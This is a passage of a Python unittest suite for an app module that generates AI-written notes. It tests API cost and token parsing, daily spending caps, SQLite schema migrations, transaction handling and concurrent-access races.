        self.assertEqual(ai_notes._usage({'usage': {'cost': 0.0065}})[3], 0.0065)
        self.assertEqual(ai_notes._usage({'usage': {
            'cost': {'total_cost': None, 'input_tokens_cost': 0.001, 'output_tokens_cost': 0.002}
        }})[3], 0.003)

    def test_usage_token_overflow_is_bounded_and_generation_finishes_transaction(self):
        self.db.commit()
        response = self.api(usage={'prompt_tokens': 10 ** 30, 'completion_tokens': 10 ** 30})
        self.assertTrue(ai_notes.generate(self.db, self.job(), response, {}))
        row = self.db.execute('SELECT prompt_tokens,completion_tokens FROM ai_notes').fetchone()
        self.assertEqual(tuple(row), (0, 0))
        self.assertFalse(self.db.in_transaction)

    def test_generate_final_update_failure_rolls_back_its_transaction(self):
        self.db.commit()
        self.db.execute("""CREATE TRIGGER fail_note_completion BEFORE UPDATE ON ai_notes
            WHEN NEW.status='done' BEGIN SELECT RAISE(ABORT,'injected update failure'); END""")
        self.db.commit()
        with self.assertRaises(sqlite3.IntegrityError):
            ai_notes.generate(self.db, self.job(), self.api(), {})
        self.assertFalse(self.db.in_transaction)

    def test_generate_detail_preserves_caller_transaction(self):
        self.db.commit()
        self.db.execute('BEGIN')
        self.assertTrue(ai_notes.generate(self.db, self.job(), self.api(), {}))
        self.assertTrue(self.db.in_transaction)
        self.db.rollback()
        self.assertEqual(self.db.execute('SELECT COUNT(*) FROM ai_notes').fetchone()[0], 0)

    def test_daily_max_invalid_values_warn_without_logging_value(self):
        with self.assertLogs('root', level='WARNING') as logs:
            self.assertEqual(ai_notes.daily_limits({'LINKCOLLECT_AI_NOTES_DAILY_MAX': '-9'})[0], ai_notes.DAILY_MAX)
        self.assertEqual(len(logs.output), 1)
        self.assertNotIn('-9', logs.output[0])

    def test_usage_invalid_cost_and_tokens_fallback_to_estimate_and_save_body(self):
        bad_costs = (
            None, '', 'N/A', '0.005', True, False, -0.5,
            float('nan'), float('inf'), float('-inf'),
            {}, {'total_cost': 'bad'}, {'total_cost': -0.1, 'input_tokens_cost': 0.001},
            {'input_tokens_cost': -0.1, 'output_tokens_cost': 0.5},
            {'input_tokens_cost': float('nan')}, [],
        )
        expected_fallback = ai_notes._estimate_cost(100, 20, True)
        for bad_cost in bad_costs:
            self.db.execute('DELETE FROM ai_notes')
            self.db.execute('DELETE FROM ai_note_attempts')
            self.db.commit()
            api = self.api(usage={'prompt_tokens': 100, 'completion_tokens': 20, 'cost': bad_cost})
            with mock.patch.object(ai_notes, 'check_dead_sources', return_value=[]):
                self.assertTrue(ai_notes.generate(self.db, self.job(), api, {}), msg=repr(bad_cost))
            note = self.db.execute('SELECT status,body,cost_estimate FROM ai_notes WHERE job_id=?', ('j1',)).fetchone()
            attempt = self.db.execute('SELECT cost_estimate FROM ai_note_attempts WHERE job_id=?', ('j1',)).fetchone()
            self.assertEqual(note['status'], 'done', msg=repr(bad_cost))
            self.assertIn('보강 설명', note['body'])
            self.assertTrue(math.isfinite(note['cost_estimate']) and note['cost_estimate'] > 0, msg=repr(bad_cost))
            self.assertAlmostEqual(note['cost_estimate'], expected_fallback, msg=repr(bad_cost))
            self.assertAlmostEqual(attempt['cost_estimate'], expected_fallback, msg=repr(bad_cost))

        self.db.execute('DELETE FROM ai_notes')
        self.db.execute('DELETE FROM ai_note_attempts')
        self.db.commit()
        api_bad_tokens = self.api(usage={'prompt_tokens': 'not-int', 'completion_tokens': True, 'cost': 'N/A'})
        with mock.patch.object(ai_notes, 'check_dead_sources', return_value=[]):
            self.assertTrue(ai_notes.generate(self.db, self.job(), api_bad_tokens, {}))
        row = self.db.execute('SELECT status,prompt_tokens,completion_tokens,cost_estimate FROM ai_notes').fetchone()
        self.assertEqual((row['status'], row['prompt_tokens'], row['completion_tokens']), ('done', 0, 0))
        self.assertAlmostEqual(row['cost_estimate'], ai_notes.SEARCH_REQUEST_FEE_ESTIMATE)

    def test_run_note_exception_with_malformed_usage_never_escapes_generate(self):
        api = mock.Mock(return_value={
            'choices': [{'message': {'content': '충분히 긴 응답 본문이지만 이후 단계에서 예외가 발생합니다.'}}],
            'citations': ['https://example.test/a'],
            'usage': {'prompt_tokens': 'bad', 'completion_tokens': None, 'cost': {'total_cost': 'N/A'}},
        })
        with mock.patch.object(ai_notes, 'extract_sources', side_effect=RuntimeError('boom')):
            self.assertFalse(ai_notes.generate(self.db, self.job(), api, {}))
        row = self.db.execute('SELECT status,error,cost_estimate FROM ai_notes WHERE job_id=?', ('j1',)).fetchone()
        self.assertEqual((row['status'], row['error']), ('failed', 'RuntimeError'))
        self.assertTrue(math.isfinite(row['cost_estimate']) and row['cost_estimate'] >= 0)
        self.assertAlmostEqual(row['cost_estimate'], ai_notes.SEARCH_REQUEST_FEE_ESTIMATE)

    def test_legacy_db_migration_preserves_32_done_rows_and_counts_only_today_idempotently(self):
        with tempfile.TemporaryDirectory() as td:
            db_path = Path(td) / 'legacy.sqlite3'
            conn = sqlite3.connect(db_path)
            conn.row_factory = sqlite3.Row
            conn.executescript("""CREATE TABLE jobs(id TEXT PRIMARY KEY);
                CREATE TABLE ai_notes (
                    job_id TEXT PRIMARY KEY REFERENCES jobs(id) ON DELETE CASCADE,
                    kind TEXT NOT NULL, body TEXT NOT NULL DEFAULT '', sources TEXT NOT NULL DEFAULT '[]',
                    model TEXT NOT NULL DEFAULT '', status TEXT NOT NULL DEFAULT 'pending',
                    error TEXT NOT NULL DEFAULT '', cost_estimate REAL NOT NULL DEFAULT 0,
                    created_at TEXT NOT NULL, updated_at TEXT NOT NULL,
                    prompt_tokens INTEGER NOT NULL DEFAULT 0, completion_tokens INTEGER NOT NULL DEFAULT 0,
                    usage TEXT NOT NULL DEFAULT '{}', attempts INTEGER NOT NULL DEFAULT 0,
                    sources_dead TEXT NOT NULL DEFAULT '[]'
                );""")
            today = datetime.now(timezone.utc).date()
            past_day = (today - timedelta(days=5)).isoformat() + 'T03:00:00+00:00'
            for i in range(5):
                jid = 'today{}'.format(i)
                conn.execute('INSERT INTO jobs VALUES(?)', (jid,))
                ts = today.isoformat() + 'T0{}:00:00+00:00'.format(i)
                created_at = ts
                updated_at = '' if i == 4 else ts
                conn.execute(
                    "INSERT INTO ai_notes(job_id,kind,body,sources,model,status,error,cost_estimate,created_at,updated_at,attempts) "
                    "VALUES(?,'development','saved body','[\"https://a.test\"]','sonar','done','',0.01,?,?,1)",
                    (jid, created_at, updated_at),
                )
            for i in range(27):
                jid = 'past{}'.format(i)
                conn.execute('INSERT INTO jobs VALUES(?)', (jid,))
                conn.execute(
                    "INSERT INTO ai_notes(job_id,kind,body,sources,model,status,error,cost_estimate,created_at,updated_at,attempts) "
                    "VALUES(?,'development','old body','[\"https://b.test\"]','sonar','done','',0.02,?,?,1)",
                    (jid, past_day, past_day),
                )
            conn.commit()

            ai_notes.ensure_schema(conn)
            self.assertFalse(conn.in_transaction)
            self.assertEqual(ai_notes.daily_usage(conn), (5, 0.05))
            self.assertEqual(conn.execute('SELECT COUNT(*) FROM ai_note_attempts').fetchone()[0], 32)
            self.assertEqual(conn.execute("SELECT COUNT(*) FROM ai_notes WHERE status='done'").fetchone()[0], 32)

            ai_notes.ensure_schema(conn)
            self.assertFalse(conn.in_transaction)
            self.assertEqual(ai_notes.daily_usage(conn), (5, 0.05))
            self.assertEqual(conn.execute('SELECT COUNT(*) FROM ai_note_attempts').fetchone()[0], 32)
            conn.close()

    def test_e91707d_db_with_empty_last_attempt_at_and_legacy_unique_migrates_cleanly(self):
        with tempfile.TemporaryDirectory() as td:
            db_path = Path(td) / 'v1.sqlite3'
            conn = sqlite3.connect(db_path)
            conn.row_factory = sqlite3.Row
            today_ts = datetime.now(timezone.utc).date().isoformat() + 'T01:00:00+00:00'
            conn.executescript("""CREATE TABLE jobs(id TEXT PRIMARY KEY);
                CREATE TABLE ai_notes (
                    job_id TEXT PRIMARY KEY REFERENCES jobs(id) ON DELETE CASCADE,
                    kind TEXT NOT NULL, body TEXT NOT NULL DEFAULT '', sources TEXT NOT NULL DEFAULT '[]',
                    model TEXT NOT NULL DEFAULT '', status TEXT NOT NULL DEFAULT 'pending',
                    error TEXT NOT NULL DEFAULT '', cost_estimate REAL NOT NULL DEFAULT 0,
                    created_at TEXT NOT NULL, updated_at TEXT NOT NULL,
                    prompt_tokens INTEGER NOT NULL DEFAULT 0, completion_tokens INTEGER NOT NULL DEFAULT 0,
                    usage TEXT NOT NULL DEFAULT '{}', attempts INTEGER NOT NULL DEFAULT 0,
                    sources_dead TEXT NOT NULL DEFAULT '[]', last_attempt_at TEXT NOT NULL DEFAULT ''
                );
                CREATE TABLE ai_note_attempts (
                    id INTEGER PRIMARY KEY AUTOINCREMENT, job_id TEXT NOT NULL, attempted_at TEXT NOT NULL,
                    cost_estimate REAL NOT NULL DEFAULT 0, UNIQUE(job_id, attempted_at)
                );
                INSERT INTO jobs VALUES('j1');""")
            conn.execute(
                "INSERT INTO ai_notes(job_id,kind,status,cost_estimate,created_at,updated_at,last_attempt_at) "
                "VALUES('j1','development','done',0.012,?,?,'')",
                (today_ts, today_ts),
            )
            conn.commit()
            ai_notes.ensure_schema(conn)
            self.assertEqual(ai_notes.daily_usage(conn), (1, 0.012))
            self.assertFalse(any(row[2] for row in conn.execute('PRAGMA index_list(ai_note_attempts)').fetchall()))
            self.assertTrue(conn.execute(
                "SELECT 1 FROM sqlite_master WHERE type='index' AND name='idx_ai_note_attempts_attempted_at'"
            ).fetchone())
            ai_notes.ensure_schema(conn)
            self.assertEqual(conn.execute('SELECT COUNT(*) FROM ai_note_attempts').fetchone()[0], 1)
            conn.close()

    def test_ensure_schema_does_not_acquire_write_lock_when_up_to_date(self):
        with tempfile.TemporaryDirectory() as td:
            db_path = Path(td) / 'lock.sqlite3'
            conn1 = sqlite3.connect(db_path, timeout=0.2)
            conn1.row_factory = sqlite3.Row
            conn1.execute('PRAGMA journal_mode=WAL')
            conn1.execute('CREATE TABLE jobs(id TEXT PRIMARY KEY)')
            conn1.commit()
            ai_notes.ensure_schema(conn1)
            self.assertFalse(conn1.in_transaction)

            conn2 = sqlite3.connect(db_path, timeout=0.2)
            conn2.execute('BEGIN IMMEDIATE')
            try:
                ai_notes.ensure_schema(conn1)
                self.assertFalse(conn1.in_transaction)
            finally:
                conn2.rollback()
                conn2.close()
                conn1.close()

    def test_attempt_table_rebuild_rolls_back_if_copy_fails(self):
        self.db.execute('DROP TABLE ai_note_attempts')
        self.db.execute('''CREATE TABLE ai_note_attempts (
            id INTEGER PRIMARY KEY AUTOINCREMENT, job_id TEXT NOT NULL, attempted_at TEXT NOT NULL,
            cost_estimate REAL NOT NULL DEFAULT 0, UNIQUE(job_id,attempted_at))''')
        self.db.execute("INSERT INTO ai_note_attempts(job_id,attempted_at,cost_estimate) VALUES('j1','old',0.2)")
        self.db.commit()
        self.db.set_authorizer(lambda action, arg1, arg2, dbname, source:
                               sqlite3.SQLITE_DENY if action == sqlite3.SQLITE_INSERT and arg1 == 'ai_note_attempts'
                               else sqlite3.SQLITE_OK)
        with self.assertRaises(sqlite3.DatabaseError):
            ai_notes.ensure_schema(self.db)
        self.db.set_authorizer(lambda *_: sqlite3.SQLITE_OK)  # None does not clear it on Python 3.9/3.10
        self.assertEqual(tuple(self.db.execute('SELECT job_id,attempted_at,cost_estimate FROM ai_note_attempts').fetchone()),
                         ('j1', 'old', 0.2))
        self.assertFalse(self.db.execute("SELECT 1 FROM sqlite_master WHERE name='ai_note_attempts_legacy'").fetchone())
        self.assertFalse(self.db.in_transaction)

    def test_concurrent_ensure_schema_rebuild_is_serialized(self):
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / 'concurrent.sqlite3'
            setup = sqlite3.connect(path)
            setup.execute('CREATE TABLE jobs(id TEXT PRIMARY KEY)')
            setup.execute('''CREATE TABLE ai_notes (
                job_id TEXT PRIMARY KEY, kind TEXT NOT NULL, body TEXT NOT NULL DEFAULT '',
                sources TEXT NOT NULL DEFAULT '[]', model TEXT NOT NULL DEFAULT '', status TEXT NOT NULL DEFAULT 'pending',
                error TEXT NOT NULL DEFAULT '', cost_estimate REAL NOT NULL DEFAULT 0,
                created_at TEXT NOT NULL, updated_at TEXT NOT NULL, prompt_tokens INTEGER NOT NULL DEFAULT 0,
                completion_tokens INTEGER NOT NULL DEFAULT 0, usage TEXT NOT NULL DEFAULT '{}',
                attempts INTEGER NOT NULL DEFAULT 0, sources_dead TEXT NOT NULL DEFAULT '[]',
                last_attempt_at TEXT NOT NULL DEFAULT '')''')
            setup.execute('''CREATE TABLE ai_note_attempts (
                id INTEGER PRIMARY KEY AUTOINCREMENT, job_id TEXT NOT NULL, attempted_at TEXT NOT NULL,
                cost_estimate REAL NOT NULL DEFAULT 0, UNIQUE(job_id,attempted_at))''')
            setup.execute("INSERT INTO ai_note_attempts(job_id,attempted_at,cost_estimate) VALUES('j','x',0.1)")
            setup.commit()
            setup.close()
            barrier = threading.Barrier(2)
            errors = []

            def migrate():
                conn = sqlite3.connect(path, timeout=5)
                try:
                    barrier.wait()
                    ai_notes.ensure_schema(conn)
                except Exception as exc:
                    errors.append(exc)
                finally:
                    conn.close()

            threads = [threading.Thread(target=migrate) for _ in range(2)]
            for thread in threads:
                thread.start()
            for thread in threads:
                thread.join(timeout=10)
            self.assertFalse(any(thread.is_alive() for thread in threads))
            self.assertEqual(errors, [])
            check = sqlite3.connect(path)
            self.assertEqual(check.execute('SELECT COUNT(*) FROM ai_note_attempts').fetchone()[0], 1)
            check.close()

    def test_concurrent_generate_at_19_calls_and_0295_usd_allows_only_one(self):
        with tempfile.TemporaryDirectory() as td:
            db_path = Path(td) / 'race.sqlite3'
            setup = sqlite3.connect(db_path)
            setup.execute('PRAGMA journal_mode=WAL')
            setup.execute('CREATE TABLE jobs(id TEXT PRIMARY KEY)')
            setup.executemany('INSERT INTO jobs VALUES(?)', [('j1',), ('j2',)])
            setup.commit()
            ai_notes.ensure_schema(setup)
            today_ts = datetime.now(timezone.utc).date().isoformat() + 'T00:01:00+00:00'
            per_cost = 0.295 / 19.0
            setup.executemany(
                'INSERT INTO ai_note_attempts(job_id,attempted_at,cost_estimate) VALUES(?,?,?)',
                [('seed{}'.format(i), today_ts, per_cost) for i in range(19)],
            )
            setup.commit()
            setup.close()

            barrier = threading.Barrier(2)
            api_calls = []
            api_lock = threading.Lock()
            results = {}

            def worker(job_id):
                conn = sqlite3.connect(db_path, timeout=10)
                conn.row_factory = sqlite3.Row
                conn.execute('PRAGMA busy_timeout=10000')
                try:
                    def api_fn(*args, **kwargs):
                        with api_lock:
                            api_calls.append(job_id)
                        return {
                            'choices': [{'message': {'content': '웹에서 확인한 보강 설명으로 근거가 충분합니다.'}}],
                            'citations': ['https://example.test/a'],
                            'usage': {'prompt_tokens': 100, 'completion_tokens': 20, 'cost': 0.008},
                        }
                    barrier.wait()
                    results[job_id] = ai_notes.generate(conn, self.job(id=job_id), api_fn, {})
                finally:
                    conn.close()

            with mock.patch.object(ai_notes, 'check_dead_sources', return_value=[]):
                t1 = threading.Thread(target=worker, args=('j1',))
                t2 = threading.Thread(target=worker, args=('j2',))
                t1.start()
                t2.start()
                t1.join(timeout=10)
                t2.join(timeout=10)

            self.assertEqual(len(api_calls), 1)
            self.assertEqual(sum(1 for ok in results.values() if ok), 1)
            check = sqlite3.connect(db_path)
            count, cost = ai_notes.daily_usage(check)
            self.assertEqual(count, 20)
            self.assertAlmostEqual(cost, 0.295 + 0.008, places=6)
            check.close()

    def test_in_flight_reserved_cost_blocks_second_connection_on_usd_cap(self):
        with tempfile.TemporaryDirectory() as td:
            db_path = Path(td) / 'inflight.sqlite3'
            setup = sqlite3.connect(db_path)
            setup.execute('PRAGMA journal_mode=WAL')
            setup.execute('CREATE TABLE jobs(id TEXT PRIMARY KEY)')
            setup.executemany('INSERT INTO jobs VALUES(?)', [('j1',), ('j2',)])
            setup.commit()
            ai_notes.ensure_schema(setup)
            today_ts = datetime.now(timezone.utc).date().isoformat() + 'T00:01:00+00:00'
            setup.execute(
                'INSERT INTO ai_note_attempts(job_id,attempted_at,cost_estimate) VALUES(?,?,?)',
                ('seed0', today_ts, 0.295),
            )
            setup.commit()
            setup.close()

            entered_api = threading.Event()
            release_api = threading.Event()
            holder = {}

            def worker1():
                conn1 = sqlite3.connect(db_path, timeout=10)
                conn1.row_factory = sqlite3.Row
                conn1.execute('PRAGMA busy_timeout=10000')
                try:
                    def slow_api(*args, **kwargs):
                        entered_api.set()
                        release_api.wait(timeout=5)
                        return {
                            'choices': [{'message': {'content': '웹에서 확인한 보강 설명으로 근거가 충분합니다.'}}],
                            'citations': ['https://example.test/a'],
                            'usage': {'prompt_tokens': 100, 'completion_tokens': 20, 'cost': 0.004},
                        }
                    holder['ok1'] = ai_notes.generate(conn1, self.job(id='j1'), slow_api, {})
                finally:
                    conn1.close()

            with mock.patch.object(ai_notes, 'check_dead_sources', return_value=[]):
                t1 = threading.Thread(target=worker1)
                t1.start()
                self.assertTrue(entered_api.wait(timeout=5))

                conn2 = sqlite3.connect(db_path, timeout=10)
                conn2.row_factory = sqlite3.Row
                conn2.execute('PRAGMA busy_timeout=10000')
                try:
                    in_flight_count, in_flight_cost = ai_notes.daily_usage(conn2)
                    self.assertEqual(in_flight_count, 2)
                    self.assertAlmostEqual(in_flight_cost, 0.295 + ai_notes.RESERVED_COST_ESTIMATE, places=6)
                    api2 = mock.Mock()
                    self.assertFalse(ai_notes.generate(conn2, self.job(id='j2'), api2, {}))
                    api2.assert_not_called()
                finally:
                    release_api.set()
                    t1.join(timeout=5)
                    final_count, final_cost = ai_notes.daily_usage(conn2)
                    conn2.close()

            self.assertTrue(holder['ok1'])
            self.assertEqual(final_count, 2)
            self.assertAlmostEqual(final_cost, 0.299, places=6)

    def test_concurrent_same_job_generate_calls_api_only_once(self):
        with tempfile.TemporaryDirectory() as td:
            db_path = Path(td) / 'samejob.sqlite3'
            setup = sqlite3.connect(db_path)
            setup.execute('PRAGMA journal_mode=WAL')
            setup.execute('CREATE TABLE jobs(id TEXT PRIMARY KEY)')
            setup.execute("INSERT INTO jobs VALUES('j1')")
            setup.commit()
            ai_notes.ensure_schema(setup)
            setup.close()

            barrier = threading.Barrier(2)
            calls = []
            lock = threading.Lock()

            def worker():
                conn = sqlite3.connect(db_path, timeout=10)
                conn.row_factory = sqlite3.Row
                conn.execute('PRAGMA busy_timeout=10000')
                try:
                    def api_fn(*args, **kwargs):
                        with lock:
                            calls.append(1)
                        return {
                            'choices': [{'message': {'content': '웹에서 확인한 보강 설명으로 근거가 충분합니다.'}}],
                            'citations': ['https://example.test/a'],
                            'usage': {'prompt_tokens': 50, 'completion_tokens': 10, 'cost': 0.005},
                        }
                    barrier.wait()
                    ai_notes.generate(conn, self.job(id='j1'), api_fn, {})
                finally:
                    conn.close()

            with mock.patch.object(ai_notes, 'check_dead_sources', return_value=[]):
                t1 = threading.Thread(target=worker)
                t2 = threading.Thread(target=worker)
                t1.start()
                t2.start()
                t1.join(timeout=10)
                t2.join(timeout=10)
            self.assertEqual(len(calls), 1)
            check = sqlite3.connect(db_path)
            self.assertEqual(check.execute('SELECT COUNT(*) FROM ai_note_attempts').fetchone()[0], 1)
            check.close()

    def test_daily_limits_reads_config_and_env_and_falls_back_safely(self):
        with mock.patch.dict(os.environ, {'LINKCOLLECT_AI_NOTES_DAILY_MAX': '12', 'LINKCOLLECT_AI_NOTES_DAILY_MAX_USD': '0.45'}, clear=False):
            self.assertEqual(ai_notes.daily_limits({}), (12, 0.45))
            self.assertEqual(ai_notes.daily_limits({'LINKCOLLECT_AI_NOTES_DAILY_MAX': '5'}), (5, 0.45))
            self.assertEqual(ai_notes.daily_limits({'LINKCOLLECT_AI_NOTES_DAILY_MAX': '0', 'LINKCOLLECT_AI_NOTES_DAILY_MAX_USD': '0'}), (0, 0.0))
        for bad_max, bad_usd in (('', ''), ('   ', 'abc'), ('-5', '-0.1'), ('NaN', 'inf'), (None, None), (True, False)):
            with mock.patch.dict(os.environ, {}, clear=True):
                self.assertEqual(
                    ai_notes.daily_limits({'LINKCOLLECT_AI_NOTES_DAILY_MAX': bad_max, 'LINKCOLLECT_AI_NOTES_DAILY_MAX_USD': bad_usd}),
                    (ai_notes.DAILY_MAX, ai_notes.DAILY_MAX_USD),
                    msg=repr((bad_max, bad_usd)),
                )

    def test_same_timestamp_attempts_do_not_collide_and_index_exists(self):
        self.assertTrue(self.db.execute(
            "SELECT 1 FROM sqlite_master WHERE type='index' AND name='idx_ai_note_attempts_attempted_at'"
        ).fetchone())
        fixed_ts = datetime.now(timezone.utc).date().isoformat() + 'T12:00:00+00:00'
        with mock.patch.object(ai_notes, 'utc_now', return_value=fixed_ts), \
                mock.patch.object(ai_notes, 'check_dead_sources', return_value=[]):
            self.assertTrue(ai_notes.generate(self.db, self.job(), self.api(), {}, force=True))
            self.assertTrue(ai_notes.generate(self.db, self.job(), self.api(), {}, force=True))
        self.assertEqual(self.db.execute('SELECT COUNT(*) FROM ai_note_attempts').fetchone()[0], 2)

    def test_backfill_spent_ignores_skipped_existing_row_and_breaks_at_exact_max_cost(self):
        import scripts.backfill_ai_notes as backfill
        with tempfile.TemporaryDirectory() as td:
            db_path = Path(td) / 'backfill_spent.sqlite3'
            conn = sqlite3.connect(db_path)
            conn.executescript("""CREATE TABLE jobs(id TEXT PRIMARY KEY,text TEXT,created_at TEXT);
                CREATE TABLE analyses(job_id TEXT,title TEXT,category TEXT,summary TEXT,cleaned_content TEXT,
                    completeness_note TEXT,structure_type TEXT,location_name TEXT,location_address TEXT);
                CREATE TABLE places(id TEXT,category_group TEXT); CREATE TABLE place_sources(job_id TEXT,place_id TEXT);
                INSERT INTO jobs VALUES('a','x','1'),('b','x','2'),('c','x','3');
                INSERT INTO analyses VALUES('a','','development','','짧은','','single_topic','',''),
                    ('b','','development','','짧은','','single_topic','',''),
                    ('c','','development','','짧은','','single_topic','','');""")
            conn.commit()
            conn.close()
            sys.modules.setdefault('cgi', mock.Mock())
            import linkcollect_app
            orig_detail = ai_notes.generate_detail

            def detail_with_external_done(db, job, api_json, config, force=False, max_attempts=ai_notes.MAX_ATTEMPTS):
                if job['id'] == 'a':
                    now = ai_notes.utc_now()
                    db.execute(
                        "INSERT INTO ai_notes(job_id,kind,body,sources,status,cost_estimate,created_at,updated_at,attempts,last_attempt_at) "
                        "VALUES('a','development','done elsewhere','[\"https://x.test\"]','done',0.05,?,?,1,?)",
                        (now, now, now),
                    )
                    db.commit()
                return orig_detail(db, job, api_json, config, force=force, max_attempts=max_attempts)

            response = {'choices': [{'message': {'content': '충분히 길고 안전한 보강 노트 내용입니다.'}}],
                        'citations': ['https://example.test'], 'usage': {'prompt_tokens': 1000, 'completion_tokens': 0, 'cost': 0.01}}
            api = mock.Mock(return_value=response)
            sleeper = mock.Mock()
            output = io.StringIO()
            with mock.patch.object(linkcollect_app, 'load_env', return_value={'LINKCOLLECT_AI_NOTES_DAILY_MAX': '', 'LINKCOLLECT_AI_NOTES_DAILY_MAX_USD': 'bad'}), \
                    mock.patch.object(ai_notes, 'generate_detail', side_effect=detail_with_external_done), \
                    mock.patch.object(ai_notes, 'check_dead_sources', return_value=[]), \
                    mock.patch.object(backfill.pipeline, 'api_json', api), \
                    mock.patch.object(backfill.time, 'sleep', sleeper), \
                    mock.patch.object(sys, 'argv', ['backfill_ai_notes', '--db', str(db_path), '--live', '--limit', '3', '--max-cost', '0.01', '--sleep', '10']), \
                    contextlib.redirect_stdout(output):
                backfill.main()
            self.assertEqual(api.call_count, 1)
            sleeper.assert_not_called()
            self.assertIn('a cost_total=0.000000', output.getvalue())
            self.assertIn('b cost_total=0.010000', output.getvalue())
            self.assertNotIn('c cost_total=', output.getvalue())


class ZeroComponentCostTest(unittest.TestCase):
    def test_zero_component_does_not_force_estimate(self):
        cost = {'total_cost': None, 'input_tokens_cost': 0.001, 'output_tokens_cost': 0.002, 'reasoning_tokens_cost': 0.0}
        self.assertAlmostEqual(ai_notes._usage({'usage': {'prompt_tokens': 10, 'cost': cost}})[3], 0.003)


if __name__ == '__main__':
    unittest.main()
